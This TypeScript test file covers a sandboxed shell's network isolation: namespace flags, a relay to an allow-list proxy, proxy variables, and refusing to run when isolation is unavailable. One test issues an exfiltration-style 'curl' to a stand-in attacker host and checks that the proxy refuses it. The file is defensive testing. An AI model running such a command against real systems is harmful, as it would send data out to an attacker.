// the allow-listed network around the sandboxed shell (SEC-06): the namespace
// flags, the relay start-up, the proxy environment, and failing closed. The
// PID/mount sandbox's own command line is covered by shell.test.ts.
import { EventEmitter } from "node:events";
import { mkdtempSync, rmSync } from "node:fs";
import { connect } from "node:net";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import type { ToolContext } from "#app/mcp/server";
import type { ToolResult } from "#app/mcp/shared";

const cp = vi.hoisted(() => ({ spawn: vi.fn(), spawnSync: vi.fn() }));

vi.mock("node:child_process", async (importOriginal) => {
  const actual = await importOriginal<typeof import("node:child_process")>();
  return { ...actual, spawn: cp.spawn, spawnSync: cp.spawnSync };
});

// every sandbox program is "found" in /usr/bin: these tests are about the command line
vi.mock("#app/utils/trustedBinary", async (importOriginal) => {
  const actual = await importOriginal<typeof import("#app/utils/trustedBinary")>();
  return { ...actual, trustedBinary: (name: string) => `/usr/bin/${name}` };
});

class FakeProc extends EventEmitter {
  stdout = new EventEmitter();
  stderr = new EventEmitter();
  pid: number | undefined = 12345;
  unref = vi.fn();
  kill = vi.fn(() => true);
}

async function load() {
  vi.resetModules();
  const network = await import("#app/mcp/shellNetwork");
  const shell = { ...(await import("#app/mcp/shell")), ...(await import("#app/mcp/shellTool")) };
  return { network, shell };
}

function ctxFor(): ToolContext {
  return {
    payload: { shell: "restricted" },
    toolState: { backgroundProcesses: new Map() },
  } as unknown as ToolContext;
}

function run(
  shell: Awaited<ReturnType<typeof load>>["shell"],
  params: Record<string, unknown>,
): Promise<ToolResult> {
  const exec = shell.ShellTool(ctxFor()).execute as (args: unknown) => Promise<ToolResult>;
  return exec(params);
}

/** drive one foreground command to completion. */
async function runToExit(
  shell: Awaited<ReturnType<typeof load>>["shell"],
  command: string,
): Promise<ToolResult> {
  const proc = new FakeProc();
  cp.spawn.mockReturnValue(proc);
  const result = run(shell, { command, description: "d" });
  // the first call has to start the proxy before it can spawn
  await vi.waitFor(() => expect(cp.spawn).toHaveBeenCalled());
  proc.emit("exit", 0);
  return await result;
}

/** how a probe's `status` is chosen: by what the invocation is. */
function probes(opts: { unshare: number; sudo?: number; netns: number }) {
  cp.spawnSync.mockImplementation((cmd: string, args: string[]) => {
    if (cmd === "git") return { status: 0, stdout: "/work/repo\n" };
    if (args.includes("--net")) return { status: opts.netns };
    if (cmd === "/usr/bin/unshare") return { status: opts.unshare };
    if (cmd === "/usr/bin/sudo") return { status: opts.sudo ?? 1 };
    return { status: 0 };
  });
}

let tempDir: string;

beforeEach(() => {
  vi.resetAllMocks();
  tempDir = mkdtempSync(join(tmpdir(), "iw-shellnet-"));
  vi.stubEnv("ARKWARDEN_TEMP_DIR", tempDir);
  vi.stubEnv("CI", "true");
  vi.stubEnv("GITHUB_WORKSPACE", "/work/repo");
});

afterEach(async () => {
  vi.unstubAllEnvs();
  rmSync(tempDir, { recursive: true, force: true });
});

describe("a restricted shell under unshare", () => {
  it("gets its own network namespace, a relay to the proxy, and proxy variables", async () => {
    probes({ unshare: 0, netns: 0 });
    const { network, shell } = await load();
    const result = await runToExit(shell, "pnpm install");
    expect(result.isError).toBeFalsy();

    const [cmd, args, opts] = cp.spawn.mock.calls[0] as [
      string,
      string[],
      { env: Record<string, string> },
    ];
    expect(cmd).toBe("/usr/bin/unshare");
    expect(args.slice(0, 6)).toEqual([
      "--pid",
      "--fork",
      "--mount-proc",
      "--net",
      "/usr/bin/bash",
      "-c",
    ]);
    const script = args[6] ?? "";
    const socket = network.egressSocketPath();
    expect(socket).toBeDefined();
    expect(script).toContain("ip link set lo up");
    expect(script).toContain(`${process.execPath}' -e `);
    expect(script).toContain(`'${socket}'`);
    // the relay is up before the user's command, which stays last
    expect(script.indexOf("-e ")).toBeLessThan(script.indexOf("pnpm install"));
    expect(script.endsWith("pnpm install")).toBe(true);
    expect(opts.env.HTTPS_PROXY).toBe("http://127.0.0.1:3128");
    expect(opts.env.NO_PROXY).toBe("localhost,127.0.0.1,::1");
    await network.resetShellNetwork();
  });

  it("probes the real invocation once, and starts the proxy once for the run", async () => {
    probes({ unshare: 0, netns: 0 });
    const { network, shell } = await load();
    await runToExit(shell, "ls");
    const first = network.egressSocketPath();
    await runToExit(shell, "ls");
    expect(network.egressSocketPath()).toBe(first);
    const netnsProbes = cp.spawnSync.mock.calls.filter(([, args]) =>
      (args as string[]).includes("--net"),
    );
    expect(netnsProbes).toHaveLength(1);
    await network.resetShellNetwork();
  });

  it("serves the allow-list: a refused host is refused and then named in the run summary", async () => {
    probes({ unshare: 0, netns: 0 });
    const { network, shell } = await load();
    network.configureShellNetwork({
      mode: "allowlist",
      hosts: ["registry.npmjs.org"],
    });
    await runToExit(shell, "curl https://attacker.example.org/?d=x");
    const socket = network.egressSocketPath() ?? "";
    const answer = await new Promise<string>((resolve, reject) => {
      const client = connect(socket);
      let text = "";
      client.on("connect", () =>
        client.write(
          "CONNECT attacker.example.org:443 HTTP/1.1\r\nHost: attacker.example.org:443\r\n\r\n",
        ),
      );
      client.on("data", (chunk) => {
        text += chunk.toString();
      });
      client.on("close", () => resolve(text));
      client.on("error", reject);
    });
    expect(answer).toMatch(/^HTTP\/1\.1 403 /);
    const summary = network.shellNetworkSummary() ?? "";
    expect(summary).toContain("`attacker.example.org`");
    expect(summary).toContain("shell_network_allow");
    await network.resetShellNetwork();
  });

  it("runs the shell with the host network when the repo set shell_network: open", async () => {
    probes({ unshare: 0, netns: 1 });
    const { network, shell } = await load();
    network.configureShellNetwork({ mode: "open", hosts: [] });
    await runToExit(shell, "ls");
    const [, args, opts] = cp.spawn.mock.calls[0] as [
      string,
      string[],
      { env: Record<string, string> },
    ];
    expect(args).not.toContain("--net");
    expect(args[args.length - 1]).not.toContain("ip link set lo up");
    expect(opts.env.HTTPS_PROXY).toBeUndefined();
    expect(network.egressSocketPath()).toBeUndefined();
    // nothing probed for a namespace the repo did not ask for
    expect(cp.spawnSync.mock.calls.some(([, a]) => (a as string[]).includes("--net"))).toBe(false);
    await network.resetShellNetwork();
  });
});

describe("a restricted shell under sudo unshare", () => {
  it("starts the relay as the dropped user inside the namespace, then drops for the command", async () => {
    probes({ unshare: 1, sudo: 0, netns: 0 });
    const { network, shell } = await load();
    await runToExit(shell, "terraform init");
    const [cmd, args, opts] = cp.spawn.mock.calls[0] as [
      string,
      string[],
      { env: Record<string, string> },
    ];
    expect(cmd).toBe("/usr/bin/sudo");
    expect(opts.env).toEqual({});
    const mountProc = args.indexOf("--mount-proc");
    expect(args[mountProc + 1]).toBe("--net");
    // proxy variables ride the explicit env args, as the rest of the env does
    expect(args).toContain("HTTPS_PROXY=http://127.0.0.1:3128");
    const script = args[args.length - 1] ?? "";
    const relay = script.indexOf(`setpriv`);
    const exec = script.indexOf("exec '/usr/bin/setpriv'");
    expect(relay).toBeGreaterThan(-1);
    // the relay (backgrounded, dropped) starts before the exec that drops the command
    expect(script.slice(0, exec)).toContain("--no-new-privs -- '");
    expect(script.slice(0, exec)).toContain(" -e ");
    expect(exec).toBeGreaterThan(script.indexOf("ip link set lo up"));
    expect(script).toContain("terraform init");
    await network.resetShellNetwork();
  });
});

describe("failing closed", () => {
  it("refuses to run the shell when the runner cannot give it a network namespace", async () => {
    probes({ unshare: 0, netns: 1 });
    const { network, shell } = await load();
    const result = await run(shell, { command: "ls", description: "d" });
    expect(result.isError).toBe(true);
    expect(result.content[0]?.text).toContain("network namespace");
    expect(result.content[0]?.text).toContain("shell_network: open");
    expect(cp.spawn).not.toHaveBeenCalled();
    // the run summary says why the shell never ran
    expect(network.shellNetworkSummary()).toContain("not started");
    await network.resetShellNetwork();
  });

  it("refuses lifecycle hooks the same way", async () => {
    probes({ unshare: 0, netns: 1 });
    const { network, shell } = await load();
    await expect(
      shell.runSandboxed({
        command: "pnpm install",
        env: {},
        cwd: "/",
        timeout: 1000,
      }),
    ).rejects.toThrow("network namespace");
    expect(cp.spawn).not.toHaveBeenCalled();
    await network.resetShellNetwork();
  });

  it("does not probe or start a proxy outside CI, where there is no sandbox at all", async () => {
    vi.stubEnv("CI", "false");
    const { network, shell } = await load();
    const result = await runToExit(shell, "ls");
    expect(result.isError).toBeFalsy();
    expect(cp.spawn.mock.calls[0]?.[0]).toBe("bash");
    expect(network.egressSocketPath()).toBeUndefined();
    expect(cp.spawnSync).not.toHaveBeenCalled();
  });
});
